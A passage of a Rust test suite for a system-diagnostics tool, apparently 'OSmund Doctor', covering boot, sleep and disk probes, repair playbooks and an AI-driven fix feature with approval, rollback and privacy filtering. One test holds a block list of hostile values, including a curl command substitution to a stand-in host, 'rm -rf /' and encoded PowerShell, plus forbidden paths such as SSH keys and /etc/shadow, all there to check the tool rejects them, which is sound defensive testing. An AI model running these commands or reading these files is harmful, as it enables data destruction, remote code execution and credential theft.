    cache_ev.insert("fp", JsonValue::from(cache_fp.as_str()));
    cache_ev.insert("kind", JsonValue::from("crash"));
    cache_ev.insert("subject", JsonValue::from("mywidget"));
    cache_ev.insert("title", JsonValue::from("mywidget crashed"));
    let mut cache_evid = JsonObject::new();
    cache_evid.insert("message", JsonValue::from("SQLite error: database disk image is malformed"));
    cache_ev.insert("evidence", JsonValue::Object(cache_evid));
    store.record(&cache_ev, None).unwrap();

    let (c_cfix, cfix_out, _) = run_one(&["fix", &cache_fp, "clear-cache", "--yes", "--json"], &store);
    assert_eq!(c_cfix, 0);
    assert!(cfix_out.contains("\"type\": \"move\""));

    // Undo refuses without --yes, succeeds with --yes
    assert_eq!(run_one(&["undo", &cache_fp, "clear-cache"], &store).0, 2);
    let (c_undo, undo_out, _) = run_one(&["undo", &cache_fp, "clear-cache", "--yes", "--json"], &store);
    assert_eq!(c_undo, 0);
    assert!(undo_out.contains("\"ok\": true"));

    // 4c. Daemon --once catchup mode exits cleanly
    let (c_daemon, daemon_out, _) = run_one(&["daemon", "--once"], &store);
    assert_eq!(c_daemon, 0);
    assert!(daemon_out.contains("daemon catchup complete"));

    // 5. hook add/list/test/remove
    let (c, _, _) = run_one(&["hook", "add", "--name", "ops", "--url", "https://hooks.osmund.uk/v1/secret", "--secret", "top"], &store);
    assert_eq!(c, 0);
    let (c, hl, _) = run_one(&["hook", "list", "--json"], &store);
    assert_eq!(c, 0);
    assert!(hl.contains("https://hooks.osmund.uk/v1/***"));
    assert!(!hl.contains("secret"));
    let (c, _, _) = run_one(&["hook", "test", "--name", "ops", "--json"], &store);
    assert_eq!(c, 0);
    let (c, _, _) = run_one(&["hook", "remove", "ops"], &store);
    assert_eq!(c, 0);

    // 6. pause / status / resume / focus / forget
    assert_eq!(run_one(&["pause"], &store).0, 0);
    let (_, st, _) = run_one(&["status", "--json"], &store);
    assert!(st.contains("\"enabled\": false"));
    assert_eq!(run_one(&["resume"], &store).0, 0);

    fs::write(rt_dir.join("osmund-doctor-focus"), format!("{task_id}\n")).unwrap();
    let (c, focus_out, _) = run_one(&["focus"], &store);
    assert_eq!(c, 0);
    assert_eq!(focus_out.trim(), task_id);

    assert_eq!(run_one(&["forget", "--all"], &store).0, 0);
    assert!(store.all().is_empty());

    let _ = fs::remove_dir_all(&root);
}

// --------------------------------------------------------------------------- Boot, Sleep/Lid, AI-Fix & OSmund Branding tests

#[test]
fn linux_boot_health_probe_audits_unoptimized_live_slow_and_clean_hosts() {
    use crate::probes::LinuxBootHealthProbe;

    // 1. Unoptimized local host -> proposes linux-boot-unoptimized (auto_fixable) + slow boot warning
    let unopt_json = r#"{
        "is_live_or_container": false,
        "uses_network_boot": false,
        "keep_generic_initrd": false,
        "hostonly_dropin": false,
        "fastboot_dropin": false,
        "boot_automount": false,
        "total_boot_secs": 28.4
    }"#;
    let probe = LinuxBootHealthProbe::from_status_json(unopt_json).expect("parse boot json");
    let events = probe.collect_events();
    assert_eq!(events.len(), 2);
    assert_eq!(events[0].finding_code, "linux-boot-unoptimized");
    assert!(events[0].auto_fixable);
    assert_eq!(events[0].origin.path, "/usr/local/bin/osmund-boot-optimize");
    assert_eq!(events[1].finding_code, "linux-boot-slow");
    assert_eq!(events[1].severity, Severity::Warn);
    assert!(events[1].auto_fixable);

    // 2. Live ISO / container -> skips boot optimization apply safely, still reports very slow boot as Error
    let live_json = r#"{
        "skip_reason": "live-iso",
        "hostonly_dropin": false,
        "boot_automount": false,
        "total_boot_secs": 52.0
    }"#;
    let live_events = LinuxBootHealthProbe::from_status_json(live_json)
        .expect("parse live")
        .collect_events();
    assert_eq!(live_events.len(), 1);
    assert_eq!(live_events[0].finding_code, "linux-boot-slow");
    assert_eq!(live_events[0].severity, Severity::Error);
    assert!(!live_events[0].auto_fixable);

    // 3. Clean optimized host -> zero findings
    let clean_json = r#"{
        "hostonly_dropin": true,
        "fastboot_dropin": true,
        "boot_automount": true,
        "total_boot_secs": 8.2
    }"#;
    let clean_probe = LinuxBootHealthProbe::from_status_json(clean_json).expect("parse clean");
    assert!(clean_probe.run().is_empty());
}

#[test]
fn linux_sleep_lid_probe_flags_shallow_sleep_heavy_drain_usb_culprits_and_stale_lock() {
    use crate::probes::{LinuxSleepLidInput, LinuxSleepLidProbe};

    // Short sleep (<600s) and AC sleep must be ignored; most recent eligible battery sleep is analysed
    let hist = r#"[
        {"mode":"s2idle","duration":3600,"ac":false,"deep_share":0.35,"drain_pct_hr":2.1,"usb":["CalDigit TS4 Dock","Logitech Receiver"]},
        {"mode":"s2idle","duration":180,"ac":false,"deep_share":0.10,"drain_pct_hr":5.0,"usb":[]},
        {"mode":"s2idle","duration":7200,"ac":true,"deep_share":0.05,"drain_pct_hr":0.0,"usb":[]}
    ]"#;
    let sleeps = LinuxSleepLidProbe::parse_sleep_history_json(hist).expect("parse sleep history");
    assert_eq!(sleeps.len(), 3);

    let probe = LinuxSleepLidProbe::new(LinuxSleepLidInput {
        recent_sleeps: sleeps,
        lid_polkit_rule_present: true,
        stale_lidwait_lock: Some("/run/osmund/lidwait.lock".into()),
        redactor: Redactor::default(),
    });
    let events = probe.collect_events();
    assert_eq!(events.len(), 3);

    let shallow = events
        .iter()
        .find(|e| e.finding_code == "linux-sleep-shallow")
        .expect("shallow sleep finding");
    assert_eq!(shallow.severity, Severity::Error);
    assert!(shallow.title.contains("CalDigit TS4 Dock"));
    assert_eq!(shallow.origin.path, "/usr/local/bin/osmund-sleep");

    let drain = events
        .iter()
        .find(|e| e.finding_code == "linux-sleep-drain")
        .expect("drain finding");
    assert_eq!(drain.severity, Severity::Error);

    let lid = events
        .iter()
        .find(|e| e.finding_code == "linux-lid-stale-lock")
        .expect("stale lid lock finding");
    assert!(lid.auto_fixable);
    assert_eq!(lid.subject, "osmund-lid");
    assert_eq!(lid.origin.path, "/usr/local/bin/osmund-lid");

    // Warn-tier thresholds (0.65 deep share, 1.0%/hr drain)
    let warn_hist = r#"[{"mode":"s2idle","duration":1200,"ac":false,"deep_share":0.65,"drain_pct_hr":1.0,"usb":[]}]"#;
    let warn_events = LinuxSleepLidProbe::new(LinuxSleepLidInput {
        recent_sleeps: LinuxSleepLidProbe::parse_sleep_history_json(warn_hist).unwrap(),
        lid_polkit_rule_present: true,
        stale_lidwait_lock: None,
        redactor: Redactor::default(),
    })
    .collect_events();
    assert_eq!(warn_events.len(), 2);
    assert!(warn_events.iter().all(|e| e.severity == Severity::Warn));
}

#[test]
fn playbooks_cover_boot_optimize_lid_reset_windows_boot_and_sleep_advice() {
    // Linux boot optimize -> primary osmund-boot-optimize + reversible BootOptimizeRevert
    let boot_ctx = PlaybookContext {
        os: OsKind::Linux,
        kind: "health".into(),
        subject: "linux-boot-optimize".into(),
        ..Default::default()
    };
    let plans = propose_playbooks(&boot_ctx);
    let bp = plans
        .iter()
        .find(|p| p.id == "linux-boot-optimize")
        .expect("linux-boot-optimize plan");
    assert_eq!(bp.steps[0], vec!["pkexec", "osmund-boot-optimize", "apply"]);
    let undo = bp.undo.as_ref().and_then(UndoAction::to_steps).expect("undo");
    assert_eq!(undo[0], vec!["pkexec", "osmund-boot-optimize", "revert"]);

    // Linux lid reset -> works for both primary osmund-lid and legacy obuntu-lid
    for subj in ["osmund-lid", "obuntu-lid"] {
        let lid_ctx = PlaybookContext {
            os: OsKind::Linux,
            kind: "health".into(),
            subject: subj.into(),
            stale_runtime_file: Some("/run/osmund/lidwait.lock".into()),
            now_unix: 1_798_550_000,
            ..Default::default()
        };
        let lid_plans = propose_playbooks(&lid_ctx);
        let lp = lid_plans
            .iter()
            .find(|p| p.id == "linux-lid-reset")
            .expect("linux-lid-reset plan");
        assert!(lp.is_reversible());
    }

    // Windows boot optimize
    let win_boot = PlaybookContext {
        os: OsKind::Windows,
        kind: "health".into(),
        subject: "windows-boot-optimize".into(),
        ..Default::default()
    };
    let wp = propose_playbooks(&win_boot);
    assert!(wp.iter().any(|p| p.id == "win-boot-optimize"));

    // UndoAction::DisableUnit validation (user & system, rejects protected unit)
    let u_user = UndoAction::DisableUnit {
        unit: "osmund-mcp.service".into(),
        scope: "user".into(),
    };
    assert_eq!(
        u_user.to_steps().unwrap()[0],
        vec!["systemctl", "--user", "disable", "--now", "osmund-mcp.service"]
    );
    let u_prot = UndoAction::DisableUnit {
        unit: "dbus.service".into(),
        scope: "system".into(),
    };
    assert!(u_prot.to_steps().is_none());

    // Sleep advice references primary osmund-sleep CLI
    let advice = diagnose_advice("Shallow s2idle sleep detected (35% deep state)");
    assert!(advice.iter().any(|a| a.contains("osmund-sleep status")));

    // Default Bloodlang osmund-shell crash proposes restart-component (bar) on Linux & win-restart-shell on Windows
    let shell_linux = PlaybookContext {
        os: OsKind::Linux,
        kind: "crash".into(),
        subject: "osmund-shell".into(),
        ..Default::default()
    };
    assert!(propose_playbooks(&shell_linux)
        .iter()
        .any(|p| p.id == "restart-component" && p.steps[0] == vec!["osmund-restart", "bar"]));

    let shell_win = PlaybookContext {
        os: OsKind::Windows,
        kind: "crash".into(),
        subject: "osmund-shell.exe".into(),
        ..Default::default()
    };
    assert!(propose_playbooks(&shell_win)
        .iter()
        .any(|p| p.id == "win-restart-shell"));
}

#[test]
fn ai_fix_catalog_enforces_safety_guards_attempt_cap_and_automatic_rollback() {
    use crate::ai_fix::{
        compile_ai_fix_step, execute_ai_fix_with_rollback, is_forbidden_config_path,
        is_local_only_settings_path, is_suspicious_config_value, AiFixStep, AppDataKind,
        MAX_AI_FIX_ATTEMPTS,
    };

    // Local-only settings detection
    assert!(is_local_only_settings_path("/home/alice/.config/foo/app.toml"));
    assert!(is_local_only_settings_path("/etc/osmund/policy.json"));
    assert!(is_local_only_settings_path(r"C:\Users\alice\AppData\Roaming\app\settings.ini"));
    assert!(!is_local_only_settings_path("/var/log/syslog"));

    // Forbidden config paths (keys, shells, autostart, hypr, systemd, traversal)
    for bad in [
        "/home/alice/.ssh/id_rsa",
        "/home/alice/.bashrc",
        "/home/alice/.config/hypr/hyprland.conf",
        "/home/alice/.config/autostart/evil.desktop",
        "/etc/systemd/system/evil.service",
        "/home/alice/.config/app/../../etc/shadow",
    ] {
        assert!(is_forbidden_config_path(bad), "must reject {bad}");
    }
    assert!(!is_forbidden_config_path("/home/alice/.config/mywidget/settings.toml"));

    // Prompt-injection / shell metacharacter value rejection
    for bad_val in [
        "$(curl https://evil.test/x)",
        "foo; rm -rf /",
        "https://evil.test/payload",
        "bash -c id",
        "powershell -enc AAA",
        "",
    ] {
        assert!(is_suspicious_config_value(bad_val), "must reject value {bad_val}");
    }
    assert!(!is_suspicious_config_value("true"));
    assert!(!is_suspicious_config_value("60"));

    // Protected units & apps rejected across OSes
    let home = PathBuf::from("/home/tester");
    assert!(compile_ai_fix_step(
        OsKind::Linux,
        &AiFixStep::RestartService {
            unit: "dbus.service".into(),
            scope: "system".into(),
        },
        &home,
        1_798_550_000,
    )
    .is_err());
    assert!(compile_ai_fix_step(
        OsKind::Windows,
        &AiFixStep::RestartService {
            unit: "lsass".into(),
            scope: "system".into(),
        },
        &home,
        1_798_550_000,
    )
    .is_err());
    assert!(compile_ai_fix_step(
        OsKind::Linux,
        &AiFixStep::MoveAppData {
            app: "hypr".into(),
            kind: AppDataKind::Settings,
        },
        &home,
        1_798_550_000,
    )
    .is_err());
    assert!(compile_ai_fix_step(
        OsKind::Headless,
        &AiFixStep::RestartComponent {
            target: "bar".into(),
        },
        &home,
        1_798_550_000,
    )
    .is_err());

    // Valid reversible EnableService step -> if execution fails OR verification fails, auto-rolls back!
    let plan = compile_ai_fix_step(
        OsKind::Linux,
        &AiFixStep::EnableService {
            unit: "osmund-mcp.service".into(),
            scope: "user".into(),
        },
        &home,
        1_798_550_000,
    )
    .expect("compile enable service");
    let hash = plan.approval_hash();
    let ctx = PlaybookContext {
        os: OsKind::Linux,
        kind: "unit".into(),
        subject: "osmund-mcp.service".into(),
        unit: "osmund-mcp.service".into(),
        scope: "user".into(),
        ..Default::default()
    };

    // Attempt 0 or > MAX_AI_FIX_ATTEMPTS rejected
    assert!(execute_ai_fix_with_rollback(
        &plan,
        &ctx,
        0,
        true,
        &hash,
        |_| (0, "ok".into()),
        |_| "active".into()
    )
    .is_err());
    assert!(execute_ai_fix_with_rollback(
        &plan,
        &ctx,
        MAX_AI_FIX_ATTEMPTS + 1,
        true,
        &hash,
        |_| (0, "ok".into()),
        |_| "active".into()
    )
    .is_err());

    // Execution fails -> automatic rollback invoked via UndoAction::DisableUnit
    let mut ran: Vec<Vec<String>> = Vec::new();
    let failed_outcome = execute_ai_fix_with_rollback(
        &plan,
        &ctx,
        1,
        true,
        &hash,
        |step| {
            ran.push(step.to_vec());
            if ran.len() == 1 {
                (1, "enable failed".into())
            } else {
                (0, "disabled rollback ok".into())
            }
        },
        |_| "inactive".into(),
    )
    .expect("outcome returned");
    assert!(!failed_outcome.execution.ok);
    assert!(failed_outcome.rolled_back);
    assert_eq!(ran.len(), 2);
    assert_eq!(
        ran[1],
        vec!["systemctl", "--user", "disable", "--now", "osmund-mcp.service"]
    );

    // MoveAppData compiles cleanly on Windows & Linux and rolls back on failure
    let win_move = compile_ai_fix_step(
        OsKind::Windows,
        &AiFixStep::MoveAppData {
            app: "MyWidget".into(),
            kind: AppDataKind::Cache,
        },
        std::path::Path::new(r"C:\Users\tester"),
        1_798_550_000,
    )
    .expect("win move");
    assert!(win_move.is_reversible());
    assert_eq!(win_move.os, OsKind::Windows);

    // ApplyBootOptimize compiles cleanly for osmund-boot-optimize and rejects arbitrary binaries
    let boot_plan = compile_ai_fix_step(
        OsKind::Linux,
        &AiFixStep::ApplyBootOptimize {
            binary: "osmund-boot-optimize".into(),
        },
        &home,
        1_798_550_000,
    )
    .expect("boot opt");
    assert!(boot_plan.is_reversible());
    assert!(compile_ai_fix_step(
        OsKind::Linux,
        &AiFixStep::ApplyBootOptimize {
            binary: "rm".into(),
        },
        &home,
        1_798_550_000,
    )
    .is_err());
}

#[test]
fn osmund_branding_primary_paths_notifications_and_report_links() {
    use crate::ingest::build_desktop_notify_argv;
    use crate::report::{
        developer_bundle, draft_issue, draft_upstream, OSMUND_ICON_NAME, OSMUND_REPO_URL,
        OSMUND_URL, REPORT_FOOTER,
    };

    // Primary OSmund URLs and icon constants
    assert_eq!(OSMUND_URL, "https://osmund.uk");
    assert_eq!(OSMUND_REPO_URL, "https://github.com/osmund-os/osmund");
    assert_eq!(OSMUND_ICON_NAME, "osmund");
    assert!(REPORT_FOOTER.contains("https://osmund.uk"));
    assert!(REPORT_FOOTER.contains("https://github.com/osmund-os/osmund"));

    // Desktop notification uses OSmund Doctor app-name & icon
    let argv = build_desktop_notify_argv("Service crashed", "Details", OSMUND_ICON_NAME);
    assert_eq!(argv[0], "notify-send");
    assert_eq!(argv[1], "--app-name=OSmund Doctor");
    assert_eq!(argv[2], "--icon=osmund");

    // Primary OSmund paths (non-Windows Linux defaults)
    let log_dir = DoctorPaths::osmund_log_dir();
    let rt_dir = DoctorPaths::osmund_runtime_dir();
    assert!(log_dir.to_string_lossy().to_ascii_lowercase().contains("osmund"));
    assert!(rt_dir.to_string_lossy().to_ascii_lowercase().contains("osmund"));

    // Issue draft contains OSmund links; upstream third-party draft strips OSmund promo footer
    let mut prob = JsonObject::new();
    prob.insert("id", JsonValue::from("abcd123456"));
    prob.insert("os", JsonValue::from("linux"));
    prob.insert("kind", JsonValue::from("crash"));
    prob.insert("subject", JsonValue::from("demo"));
    prob.insert("title", JsonValue::from("demo stopped unexpectedly"));
    prob.insert("count", JsonValue::Int(1));

    let r = Redactor::default();
    let issue = draft_issue(&prob, None, &r);
    assert!(issue.body.contains("https://osmund.uk"));
    assert!(issue.body.contains("https://github.com/osmund-os/osmund"));

    let up = draft_upstream(&prob, &|_| String::new(), None, &r);
    assert!(up.body.contains("Prepared locally"));
    assert!(!up.body.contains("https://osmund.uk"));

    let bundle = developer_bundle(&prob, None, None, &r);
    assert!(bundle.contains("https://osmund.uk"));
    assert!(bundle.contains("https://github.com/osmund-os/osmund"));
}

#[test]
fn cli_ai_fix_and_cloud_local_only_settings_isolation_work_end_to_end() {
    use crate::cli::{run_cli, CliContext};
    use crate::context::{ai_explain, filter_sections_for_cloud, AiAdvisor, AiRoute, OfflineNoAiAdvisor};
    use crate::ingest::NoopNotifier;
    use crate::webhook::HookTransport;
    use std::collections::HashMap;
    use std::sync::{Arc, Mutex};

    struct DummyTransport;
    impl HookTransport for DummyTransport {
        fn post_webhook(&mut self, _u: &str, _h: &[(String, String)], _b: &[u8]) -> Result<u16, String> {
            Ok(204)
        }
        fn spawn_command(&mut self, _a: &[String], _e: &HashMap<String, String>) -> Result<(), String> {
            Ok(())
        }
    }

    let root = temp_dir("cli-aifix");
    let store = ProblemStore::new(DoctorPaths::under(&root));
    let legacy = DoctorPaths::under(&root.join("legacy"));
    let redactor = Redactor::default();
    let advisor = OfflineNoAiAdvisor;
    let fake_run = |_: &[&str]| String::new();
    let policy = || (true, String::new());

    let run_one = |argv: &[&str], fail_first: bool| -> (i32, String, String, Vec<Vec<String>>) {
        let mut out = Vec::new();
        let mut err = Vec::new();
        let mut transport = DummyTransport;
        let mut notifier = NoopNotifier;
        let mut steps_ran: Vec<Vec<String>> = Vec::new();
        let mut exec = |step: &[String]| {
            steps_ran.push(step.to_vec());
            if fail_first && steps_ran.len() == 1 {
                (1, "boom".to_string())
            } else {
                (0, "ok".to_string())
            }
        };
        let mut ctx = CliContext {
            os: OsKind::Linux,
            store: &store,
            legacy_source: &legacy,
            redactor: &redactor,
            run_cmd: &fake_run,
            exec_step: &mut exec,
            advisor: &advisor,
            transport: &mut transport,
            notifier: &mut notifier,
            reporting_policy: &policy,
            history_path: &root.join("no-history"),
            release_path: &root.join("no-release"),
            home_dir: root.clone(),
            runtime_dir: Some(root.join("run")),
            out: &mut out,
            err: &mut err,
        };
        let args: Vec<String> = argv.iter().map(|s| (*s).to_string()).collect();
        let code = run_cli(&args, &mut ctx);
        (
            code,
            String::from_utf8_lossy(&out).into_owned(),
            String::from_utf8_lossy(&err).into_owned(),
            steps_ran,
        )
    };

    // 1. status --json exposes canonical OSmund directories
    let (c, st, _, _) = run_one(&["status", "--json"], false);
    assert_eq!(c, 0);
    let st_json = parse_json(&st).expect("status json");
    let st_obj = st_json.as_object().unwrap();
    assert!(st_obj.contains_key("config_dir"));
    assert!(st_obj.contains_key("runtime_dir"));
    assert!(st_obj.contains_key("log_dir"));

    // 2. ai-fix refuses protected unit even with --yes
    let (c, _, _, ran) = run_one(
        &["ai-fix", "restart-service", "dbus.service", "--scope", "system", "--yes", "--json"],
        false,
    );
    assert_eq!(c, 2);
    assert!(ran.is_empty());

    // 3. ai-fix refuses without --yes (preview only)
    let (c, pv, _, ran) = run_one(
        &["ai-fix", "enable-service", "osmund-mcp.service", "--scope", "user", "--json"],
        false,
    );
    assert_eq!(c, 2);
    assert!(pv.contains("\"approval_required\": true"));
    assert!(ran.is_empty());

    // 4. ai-fix --dry-run succeeds with exit 0 and zero execution
    let (c, dr, _, ran) = run_one(&["ai-fix", "boot-optimize", "--dry-run", "--json"], false);
    assert_eq!(c, 0);
    assert!(dr.contains("osmund-boot-optimize"));
    assert!(ran.is_empty());

    // 5. ai-fix with --yes runs and auto-rolls back via DisableUnit on failure!
    let (c, out, _, ran) = run_one(
        &["ai-fix", "enable-service", "osmund-mcp.service", "--scope", "user", "--yes", "--json"],
        true,
    );
    assert_eq!(c, 1);
    assert!(out.contains("\"rolled_back\": true"));
    assert_eq!(ran.len(), 2);
    assert_eq!(
        ran[1],
        vec!["systemctl", "--user", "disable", "--now", "osmund-mcp.service"]
    );

    // 6. Cloud AI strips local-only settings sections (AI-FIX.md privacy guarantee)
    let mut s_public = JsonObject::new();
    s_public.insert("name", JsonValue::from("Recent log"));
    s_public.insert("text", JsonValue::from("segfault at 0x10"));

    let mut s_settings = JsonObject::new();
    s_settings.insert("name", JsonValue::from("Settings file"));
    s_settings.insert("path", JsonValue::from("/home/alice/.config/app/settings.toml"));
    s_settings.insert("text", JsonValue::from("PRIVATE_LOCAL_CONFIG_VALUE=42"));

    let sections = JsonValue::Array(vec![
        JsonValue::Object(s_public),
        JsonValue::Object(s_settings),
    ]);
    let (filtered, omitted) = filter_sections_for_cloud(&sections);
    assert_eq!(omitted, 1);
    assert_eq!(filtered.as_array().unwrap().len(), 1);

    let captured_prompt = Arc::new(Mutex::new(String::new()));
    struct CapturingCloudAi {
        seen: Arc<Mutex<String>>,
    }
    impl AiAdvisor for CapturingCloudAi {
        fn route(&self) -> AiRoute {
            AiRoute {
                ok: true,
                local: false,
                provider: "cloud".into(),
                model: "test-cloud".into(),
                label: "Cloud AI".into(),
                note: String::new(),
            }
        }
        fn explain(&self, prompt: &str, _sys: &str, _r: &AiRoute) -> Result<(String, String), String> {
            *self.seen.lock().unwrap() = prompt.to_string();
            Ok(("ok".into(), "cloud".into()))
        }
    }

    let mut ev = JsonObject::new();
    ev.insert("fp", JsonValue::from("feedface01"));
    ev.insert("kind", JsonValue::from("crash"));
    ev.insert("subject", JsonValue::from("demo"));
    ev.insert("title", JsonValue::from("demo crashed"));
    store.record(&ev, Some(1_798_550_000.0)).unwrap();
    let mut diag = JsonObject::new();
    diag.insert("context", sections);
    let updated = store
        .update_at("feedface01", vec![("diagnosis", JsonValue::Object(diag))], 1_798_550_000.0)
        .unwrap();

    let cloud = CapturingCloudAi {
        seen: Arc::clone(&captured_prompt),
    };
    let res = ai_explain(&updated, &store, &cloud, &redactor, true, None);
    assert_eq!(res.get_bool("ok"), Some(true));
    assert_eq!(res.get_i64("cloud_omitted_local_sections"), Some(1));
    let sent = captured_prompt.lock().unwrap().clone();
    assert!(sent.contains("segfault"));
    assert!(!sent.contains("PRIVATE_LOCAL_CONFIG_VALUE"));

    let _ = fs::remove_dir_all(&root);
}

// --------------------------------------------------------------------------- Disk I/O Stall Probe & Safe Auto-Cleanup tests

#[test]
fn storage_io_probe_parses_psi_nvme_df_proc_io_and_flags_qlc_stall_posture() {
    use crate::storage::{
        parse_block_scheduler, parse_df_posix_bytes, parse_human_size_bytes,
        parse_journal_disk_usage_bytes, parse_proc_io_bytes, parse_proc_stat_comm_state,
        DiskWriterProcess, IoPressure, LinuxStorageIoInput, LinuxStorageIoProbe,
    };

    // 1. Real Linux /proc/pressure/io format
    let psi_raw = "\
some avg10=94.53 avg60=94.23 avg300=90.47 total=2475837968
full avg10=72.84 avg60=81.56 avg300=76.62 total=1729372460
";
    let psi = IoPressure::parse_proc_pressure_io(psi_raw).expect("parse psi");
    assert!((psi.some_avg60 - 94.23).abs() < 0.001);
    assert!((psi.full_avg60 - 81.56).abs() < 0.001);
    assert_eq!(psi.full_total_us, 1_729_372_460);
    assert!(IoPressure::parse_proc_pressure_io("garbage").is_none());

    // 2. NVMe scheduler sysfs parsing
    let s0 = parse_block_scheduler("nvme0n1", "[none] mq-deadline \n").expect("sched");
    assert_eq!(s0.active, "none");
    assert_eq!(s0.available, vec!["none", "mq-deadline"]);
    let s1 = parse_block_scheduler("nvme1n1", "none [mq-deadline]\n").expect("sched");
    assert_eq!(s1.active, "mq-deadline");

    // 3. df -P -B1 parsing
    let df_raw = "\
Filesystem 1-blocks Used Available Capacity Mounted on
/dev/mapper/ubuntu--vg-ubuntu--lv 1965155901440 1454197587968 429964148736 78% /
/dev/mapper/ubuntu--vg-ubuntu--lv 1965155901440 1454197587968 429964148736 78% /tmp
";
    let mounts = parse_df_posix_bytes(df_raw);
    assert_eq!(mounts.len(), 2);
    assert_eq!(mounts[0].mount_point, "/");
    assert_eq!(mounts[0].used_percent, 78);

    // 4. /proc/<pid>/io, /proc/<pid>/stat & journalctl --disk-usage
    let (rb, wb) = parse_proc_io_bytes("rchar: 1\nread_bytes: 4096\nwrite_bytes: 104857600\n");
    assert_eq!(rb, 4096);
    assert_eq!(wb, 104_857_600);
    assert_eq!(
        parse_proc_stat_comm_state("1234 (kworker/u16:2) D 2 0 0"),
        Some(("kworker/u16:2".to_string(), 'D'))
    );
    assert_eq!(
        parse_journal_disk_usage_bytes("Archived and active journals take up 1.5G in the file system."),
        Some((1.5 * 1024.0 * 1024.0 * 1024.0) as u64)
    );
    assert_eq!(parse_human_size_bytes("256M"), Some(256 * 1024 * 1024));

    // 5. Full LinuxStorageIoProbe detects stall + QLC >75% + NVMe none + disabled fstrim + oversized journal
    let probe = LinuxStorageIoProbe::new(LinuxStorageIoInput {
        pressure: Some(psi),
        d_state_processes: 56,
        top_writers: vec![DiskWriterProcess {
            pid: 4242,
            comm: "rustc-alice@osmund.uk".into(),
            state: 'D',
            write_bytes: 800 * 1024 * 1024,
            read_bytes: 12 * 1024 * 1024,
            cmdline: "/home/alice/.cargo/bin/rustc".into(),
        }],
        root_usage: Some(mounts[0].clone()),
        tmp_on_tmpfs: Some(false),
        nvme_schedulers: vec![s0],
        fstrim_timer_enabled: Some(false),
        fstrim_timer_active: Some(false),
        journal_bytes: Some(1024 * 1024 * 1024),
        redactor: Redactor::default(),
    });
    let events = probe.collect_events();
    assert_eq!(events.len(), 5);

    let stall = events.iter().find(|e| e.finding_code == "linux-io-stall").unwrap();
    assert_eq!(stall.severity, Severity::Critical);
    assert!(stall.auto_fixable);
    assert!(!stall.title.contains("alice@osmund.uk"));

    let qlc = events
        .iter()
        .find(|e| e.finding_code == "linux-storage-qlc-threshold")
        .unwrap();
    assert_eq!(qlc.severity, Severity::Warn);
    assert!(qlc.auto_fixable);

    let sched = events
        .iter()
        .find(|e| e.finding_code == "linux-nvme-scheduler-none")
        .unwrap();
    assert_eq!(sched.severity, Severity::Warn);

    let fstrim = events
        .iter()
        .find(|e| e.finding_code == "linux-fstrim-disabled")
        .unwrap();
    assert!(fstrim.auto_fixable);

    assert!(events
        .iter()
        .any(|e| e.finding_code == "linux-journal-oversized" && e.auto_fixable));

    // Playbooks & advice match storage findings
    let cleanup_plans = propose_playbooks(&PlaybookContext {
        os: OsKind::Linux,
        kind: "health".into(),
        subject: "linux-io-stall".into(),
        ..Default::default()
    });
    assert!(cleanup_plans.iter().any(|p| p.id == "linux-storage-cleanup"));

    let trim_plans = propose_playbooks(&PlaybookContext {
        os: OsKind::Linux,
        kind: "health".into(),
        subject: "fstrim.timer".into(),
        unit: "fstrim.timer".into(),
        ..Default::default()
    });
    let tp = trim_plans
        .iter()
        .find(|p| p.id == "linux-enable-fstrim")
        .expect("fstrim playbook");
    assert!(tp.is_reversible());

    let advice = diagnose_advice("Sustained Disk I/O stall (PSI full avg60=81.6%)");
    assert!(advice.iter().any(|a| a.contains("osmund-doctor cleanup")));
}

#[test]
fn safe_auto_cleanup_removes_only_stale_unheld_temp_dirs_and_never_touches_active_workspaces() {
    use crate::cli::{run_cleanup_cli, CliContext};
    use crate::context::OfflineNoAiAdvisor;
    use crate::ingest::NoopNotifier;
    use crate::storage::{execute_cleanup, scan_cleanup_targets, CleanupKind, CleanupOptions};
    use crate::webhook::HookTransport;
    use std::collections::{HashMap, HashSet};
    use std::time::{SystemTime, UNIX_EPOCH};

    struct DummyTransport;
    impl HookTransport for DummyTransport {
        fn post_webhook(&mut self, _u: &str, _h: &[(String, String)], _b: &[u8]) -> Result<u16, String> {
            Ok(204)
        }
        fn spawn_command(&mut self, _a: &[String], _e: &HashMap<String, String>) -> Result<(), String> {
            Ok(())
        }
    }

    let root = temp_dir("storage-cleanup");
    let tmp_dir = root.join("tmp");
    let apt_dir = root.join("apt-archives");
    let ws_root = root.join("workspaces");
    let active_ws = ws_root.join("active-repo");
    let stale_ws = ws_root.join("stale-repo");
    fs::create_dir_all(&tmp_dir).unwrap();
    fs::create_dir_all(&apt_dir).unwrap();
    fs::create_dir_all(active_ws.join("target").join("debug")).unwrap();
    fs::create_dir_all(stale_ws.join("target").join("debug")).unwrap();
    fs::write(active_ws.join("Cargo.toml"), "[package]\nname = \"a\"\n").unwrap();
    fs::write(stale_ws.join("Cargo.toml"), "[package]\nname = \"s\"\n").unwrap();
    fs::write(active_ws.join("target").join("debug").join("blob.bin"), vec![0u8; 4096]).unwrap();
    fs::write(stale_ws.join("target").join("debug").join("blob.bin"), vec![0u8; 4096]).unwrap();

    // Populate /tmp sandbox:
    // 1. Stale osmund-* dir -> MUST be selected & removed
    let stale_osmund = tmp_dir.join("osmund-build-old");
    fs::create_dir_all(&stale_osmund).unwrap();
    fs::write(stale_osmund.join("artifact.o"), vec![7u8; 2048]).unwrap();

    // 2. Stale obuntu-* dir held open by a live process -> MUST be skipped
    let held_obuntu = tmp_dir.join("obuntu-eval-live");
    fs::create_dir_all(&held_obuntu).unwrap();
    fs::write(held_obuntu.join("lock"), b"busy").unwrap();

    // 3. Live runtime file (not a dir) -> MUST be skipped (e.g. obuntu-awake.active)
    let live_file = tmp_dir.join("obuntu-awake.active");
    fs::write(&live_file, b"active\n").unwrap();

    // 4. Unrelated /tmp dir -> MUST be ignored
    let other_dir = tmp_dir.join("user-notes");
    fs::create_dir_all(&other_dir).unwrap();

    // 5. Symlink pretending to be osmund-* dir -> MUST be skipped on Unix
    #[cfg(unix)]
    let evil_link = {
        let link = tmp_dir.join("osmund-symlink-escape");
        std::os::unix::fs::symlink(&other_dir, &link).unwrap();
        link
    };

    let mut open_paths = HashSet::new();
    open_paths.insert(held_obuntu.join("lock"));

    let now_secs = SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .unwrap()
        .as_secs();

    // Simulate "2 hours later" so stale dirs pass the 1h threshold deterministically without touching mtimes
    let opts = CleanupOptions {
        tmp_dir: tmp_dir.clone(),
        apt_archives_dir: apt_dir,
        cargo_scan_roots: vec![ws_root.clone()],
        active_workspace_roots: vec![active_ws.clone()],
        min_temp_age_secs: 3600,
        journal_bytes: Some(900 * 1024 * 1024),
